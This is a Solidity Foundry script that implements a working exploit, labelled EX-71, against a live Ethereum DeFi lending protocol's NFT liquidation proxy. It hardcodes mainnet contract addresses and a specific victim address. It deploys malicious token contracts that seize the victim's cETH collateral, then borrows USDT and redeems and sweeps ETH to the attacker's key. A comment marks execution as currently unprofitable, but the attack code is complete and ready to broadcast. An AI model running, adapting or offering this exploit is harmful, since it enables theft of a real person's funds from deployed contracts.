// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20D {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external;
    function transfer(address, uint256) external;
    function transferFrom(address, address, uint256) external;
}

interface IComptrollerD {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
    function getAccountLiquidity(address) external view returns (uint256, uint256, uint256);
}

interface ICEtherD {
    function liquidateBorrow(address borrower, address cTokenCollateral) external payable;
    function redeem(uint256) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function exchangeRateStored() external view returns (uint256);
    function getCash() external view returns (uint256);
    function totalBorrows() external view returns (uint256);
    function totalReserves() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
    function mint() external payable;
}

interface ICErc20D {
    function borrow(uint256) external returns (uint256);
    function repayBorrow(uint256) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function getCash() external view returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
}

interface INFTLiquidationProxyD {
    function liquidateWithSingleRepay(address payable borrower, address cTokenCollateral, address cTokenRepay, uint256 repayAmount) external payable;
    function extraRepayAmount() external view returns (uint256);
    function isNFTLiquidation() external view returns (bool);
    function comptroller() external view returns (address);
}

/// @dev Attacker-controlled ERC20 whose transfer/approve/balance functions are all no-ops.
contract MalTokenDrops {
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
}

/// @dev Attacker-controlled cTokenRepay. When NFTLiquidationG1 calls liquidateBorrow, this
/// contract triggers the real D1-ETH liquidation with 1 wei of real ETH. The Comptroller reads
/// the proxy's extraRepayAmount and credits 401,124,466 cETH to this contract.
contract MalCTokenDrops {
    address public constant VICTIM = 0xAc9d7336eC3DF01596bD3bF20Ff53ACc66bb4761;
    address public constant D1_ETH = 0xD72929e284E8bc2f7458A6302bE961B91bccB339;
    address public constant COMPTROLLER = 0xB70FB69a522ed8D4613C4C720F91F93a836EE2f5;
    address public immutable malToken;
    address public immutable owner;

    constructor(address _malToken, address _owner) payable {
        malToken = _malToken;
        owner = _owner;
    }

    receive() external payable {}

    // ICtoken subset consumed by NFTLiquidationG1.liquidateWithSingleRepayFresh
    function borrowBalanceCurrent(address) external pure returns (uint256) { return 0; }
    function underlying() external view returns (address) { return malToken; }
    function liquidateBorrow(address, uint256, address) external payable returns (uint256) {
        ICEtherD(D1_ETH).liquidateBorrow{value: 1 wei}(VICTIM, D1_ETH);
        return 0;
    }
    function mint(uint256) external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }

    /// @dev Optional $1 USDT realization: use seized cETH as collateral and borrow the entire
    /// 1 USDT cash in D1-USDT (borrowGuardianPaused=false, cash=1,000,000 units).
    function borrowUsdt(address cUsdt, address usdt, uint256 amount) external {
        require(msg.sender == owner, "EX71: owner only");
        require(amount > 0, "EX71: amount 0");
        address[] memory markets = new address[](1);
        markets[0] = D1_ETH;
        uint256[] memory errs = IComptrollerD(COMPTROLLER).enterMarkets(markets);
        require(errs.length == 1 && errs[0] == 0, "EX71: enterMarkets failed");
        uint256 err = ICErc20D(cUsdt).borrow(amount);
        require(err == 0, "EX71: borrow failed");
        uint256 bal = IERC20D(usdt).balanceOf(address(this));
        require(bal > 0, "EX71: no USDT");
        IERC20D(usdt).transfer(msg.sender, bal);
    }

    /// @dev Later realization after enough third-party cash enters D1-ETH. Optional USDT debt
    /// repayment is pulled from the Runner (which pulls from the EOA owner first).
    function redeemAndSweep(address cUsdt, address usdt, uint256 repayAmount) external {
        require(msg.sender == owner, "EX71: owner only");
        if (repayAmount > 0) {
            IERC20D(usdt).transferFrom(msg.sender, address(this), repayAmount);
            IERC20D(usdt).approve(cUsdt, repayAmount);
            uint256 rerr = ICErc20D(cUsdt).repayBorrow(repayAmount);
            require(rerr == 0, "EX71: repay failed");
        }
        uint256 bal = ICEtherD(D1_ETH).balanceOf(address(this));
        require(bal > 0, "EX71: no cETH");
        uint256 err = ICEtherD(D1_ETH).redeem(bal);
        require(err == 0, "EX71: redeem failed (cash still insufficient)");
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "EX71: ETH transfer failed");
    }
}

/// @notice One-transaction exploit runner: deployment constructs MalTokenDrops + MalCTokenDrops
/// (funded with 1 wei) and immediately calls the vulnerable NFTLiquidationProxy. The recipient of
/// seized cETH is malCToken, owned by this runner. Runner owner is the broadcasting EOA.
contract DropsAttackRunner {
    address public constant VICTIM = 0xAc9d7336eC3DF01596bD3bF20Ff53ACc66bb4761;
    address public constant PROXY = 0x11FF91f17E43C2C5C241850d261CaE5Febb9B439;
    address public constant D1_ETH = 0xD72929e284E8bc2f7458A6302bE961B91bccB339;
    address public constant D1_USDC = 0x7489c6BaAba57d9a431642b26E034aCD191039f7;
    address public constant D1_USDT = 0xb4F88dc4783D7395bBC1B8cE64C66580Cde3c13A;
    address public constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;

    address public immutable owner;
    MalTokenDrops public immutable malToken;
    MalCTokenDrops public immutable malCToken;
    uint256 public seized;

    constructor(address _owner, uint256 borrowAmount) payable {
        require(msg.value == 1 wei, "EX71: seed 1 wei");
        owner = _owner;
        malToken = new MalTokenDrops();
        malCToken = new MalCTokenDrops{value: 1 wei}(address(malToken), address(this));

        uint256 targetSeize = ICEtherD(D1_ETH).balanceOf(VICTIM);
        uint256 exchangeRate = ICEtherD(D1_ETH).exchangeRateStored();
        uint256 totalRepay = (targetSeize * exchangeRate) / 1e18;
        require(targetSeize > 0 && totalRepay > 1, "EX71: state changed");
        uint256 repayAmount = totalRepay - 1;

        INFTLiquidationProxyD(PROXY).liquidateWithSingleRepay(
            payable(VICTIM), D1_USDC, address(malCToken), repayAmount
        );
        seized = ICEtherD(D1_ETH).balanceOf(address(malCToken));
        require(seized > (targetSeize * 9) / 10, "EX71: seize too small");
        require(INFTLiquidationProxyD(PROXY).extraRepayAmount() == 0, "EX71: extra repay not cleared");

        if (borrowAmount > 0) {
            require(borrowAmount <= 1000000, "EX71: borrow > 1 USDT cash cap");
            malCToken.borrowUsdt(D1_USDT, USDT, borrowAmount);
            uint256 bal = IERC20D(USDT).balanceOf(address(this));
            require(bal > 0, "EX71: no USDT received");
            IERC20D(USDT).transfer(_owner, bal);
        }
    }

    receive() external payable {}

    function borrowUsdt(uint256 amount) external {
        require(msg.sender == owner, "EX71: owner only");
        malCToken.borrowUsdt(D1_USDT, USDT, amount);
        uint256 bal = IERC20D(USDT).balanceOf(address(this));
        require(bal > 0, "EX71: no USDT received");
        IERC20D(USDT).transfer(owner, bal);
    }

    function redeemAndSweep(uint256 repayAmount) external {
        require(msg.sender == owner, "EX71: owner only");
        if (repayAmount > 0) {
            IERC20D(USDT).transferFrom(msg.sender, address(this), repayAmount);
            IERC20D(USDT).approve(address(malCToken), repayAmount);
        }
        malCToken.redeemAndSweep(D1_USDT, USDT, repayAmount);
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "EX71: ETH to owner failed");
    }
}

/// @notice Guarded reference execution for EX-71 (Drops NFTLiquidationG1 extraRepayAmount bug).
/// VERDICT NO-GO at pin 26682631: D1-ETH cash is 8 wei; self-supply is circular (zero profit);
/// only the 1 USDT D1-USDT borrow (~$0.79 net after gas) is liquid now. Never broadcast without
/// reading ../REPORT.md and README.md. Requires PRIVATE_KEY and RPC_URL from env only.
contract Ex71Drops is Script {
    address constant PROXY = 0x11FF91f17E43C2C5C241850d261CaE5Febb9B439;
    address constant PROXY_IMPL = 0x55666407d146e19B0Ca5F618Ee29566C157c5d95;
    address constant COMPTROLLER = 0xB70FB69a522ed8D4613C4C720F91F93a836EE2f5;
    address constant COMPTROLLER_IMPL = 0xbE36092d081B25BE69777fA05C51F96fC6D91f23;
    address constant D1_ETH = 0xD72929e284E8bc2f7458A6302bE961B91bccB339;
    address constant D1_USDC = 0x7489c6BaAba57d9a431642b26E034aCD191039f7;
    address constant D1_USDT = 0xb4F88dc4783D7395bBC1B8cE64C66580Cde3c13A;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant VICTIM = 0xAc9d7336eC3DF01596bD3bF20Ff53ACc66bb4761;

    bytes32 constant H_PROXY = 0x51ba61a472e6d5093bbe86e17892199401fdc0e831ec99ff420bf15c21bec050;
    bytes32 constant H_PROXY_IMPL = 0x9f644358c0eae21ad3616d47ed451e1c5ae7cf9bcf25fb1ce1a162bccebbf583;
    bytes32 constant H_COMPTROLLER = 0xec8f3dafa73f9719b30274fee27702b446f56ba544aa9993d757e35a25aaac58;
    bytes32 constant H_COMPTROLLER_IMPL = 0x479afe7677db3b84b69a8af52132b396639ae1e41c4747257c1e565322c11d43;
    bytes32 constant H_D1_ETH = 0x553bc4b76d069389da475d47fd08b5614bd873bf7f127c2553f4c1d520fd589b;
    bytes32 constant H_D1_USDC = 0x38ce00555fa4f2df3542f510a246918b9169d78267bc6b8f6cb6dce452a835e7;

    function run() external {
        require(block.chainid == 1, "EX71: chain-id must be 1");
        require(keccak256(PROXY.code) == H_PROXY, "EX71: proxy codehash changed");
        require(keccak256(PROXY_IMPL.code) == H_PROXY_IMPL, "EX71: proxy impl codehash changed");
        require(keccak256(COMPTROLLER.code) == H_COMPTROLLER, "EX71: comptroller codehash changed");
        require(keccak256(COMPTROLLER_IMPL.code) == H_COMPTROLLER_IMPL, "EX71: comptroller impl changed");
        require(keccak256(D1_ETH.code) == H_D1_ETH, "EX71: D1-ETH codehash changed");
        require(keccak256(D1_USDC.code) == H_D1_USDC, "EX71: D1-USDC codehash changed");
        require(INFTLiquidationProxyD(PROXY).comptroller() == COMPTROLLER, "EX71: proxy comptroller changed");
        require(INFTLiquidationProxyD(PROXY).isNFTLiquidation(), "EX71: not NFT liquidation");
        require(INFTLiquidationProxyD(PROXY).extraRepayAmount() == 0, "EX71: extraRepayAmount nonzero");

        uint256 victimCeth = ICEtherD(D1_ETH).balanceOf(VICTIM);
        require(victimCeth > 0, "EX71: victim cETH zero (already seized?)");
        uint256 exchangeRate = ICEtherD(D1_ETH).exchangeRateStored();
        uint256 cash = ICEtherD(D1_ETH).getCash();
        uint256 usdtCash = ICErc20D(D1_USDT).getCash();
        uint256 expectedSeize = (victimCeth * 95) / 100;
        uint256 claimValue = (expectedSeize * exchangeRate) / 1e18;

        console2.log("EX71 chainid", block.chainid);
        console2.log("EX71 block", block.number);
        console2.log("EX71 proxy extraRepayAmount", INFTLiquidationProxyD(PROXY).extraRepayAmount());
        console2.log("EX71 victim cETH", victimCeth);
        console2.log("EX71 D1-ETH cash wei", cash);
        console2.log("EX71 expected seized cETH", expectedSeize);
        console2.log("EX71 seized claim ETH wei", claimValue);
        console2.log("EX71 D1-USDT cash units", usdtCash);

        bool preflightOnly = vm.envOr("EX71_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            console2.log("EX71 preflight-only OK (no transaction signed or sent)");
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory stage = vm.envOr("EX71_STAGE", string("drain"));

        if (keccak256(bytes(stage)) == keccak256(bytes("drain"))) {
            uint256 borrowAmt = vm.envOr("EX71_BORROW_USDT", uint256(0));
            require(borrowAmt <= 1000000, "EX71: borrow > 1 USDT cash cap");
            vm.startBroadcast(pk);
            DropsAttackRunner runner = new DropsAttackRunner{value: 1 wei}(attacker, borrowAmt);
            console2.log("EX71 runner", address(runner));
            console2.log("EX71 malCToken", address(runner.malCToken()));
            console2.log("EX71 seized cETH", runner.seized());
            if (borrowAmt > 0) {
                console2.log("EX71 borrowed USDT units", IERC20D(USDT).balanceOf(attacker));
            }
            vm.stopBroadcast();
            require(runner.seized() > (victimCeth * 9) / 10, "EX71: seized <90%");
            require(INFTLiquidationProxyD(PROXY).extraRepayAmount() == 0, "EX71: extra repay not cleared");
            console2.log("EX71 drain complete; D1-ETH cash still wei", ICEtherD(D1_ETH).getCash());
        } else if (keccak256(bytes(stage)) == keccak256(bytes("redeem"))) {
            address runnerAddr = vm.envAddress("EX71_RUNNER");
            require(runnerAddr.code.length > 0, "EX71: EX71_RUNNER not a contract");
            DropsAttackRunner runner = DropsAttackRunner(payable(runnerAddr));
            require(runner.owner() == attacker, "EX71: runner owner mismatch");
            uint256 repayAmt = vm.envOr("EX71_REPAY_USDT", uint256(0));
            vm.startBroadcast(pk);
            if (repayAmt > 0) {
                IERC20D(USDT).approve(runnerAddr, repayAmt);
            }
            runner.redeemAndSweep(repayAmt);
            vm.stopBroadcast();
            console2.log("EX71 redeem complete; attacker ETH", attacker.balance);
        } else {
            revert("EX71_STAGE must be drain or redeem");
        }
    }
}
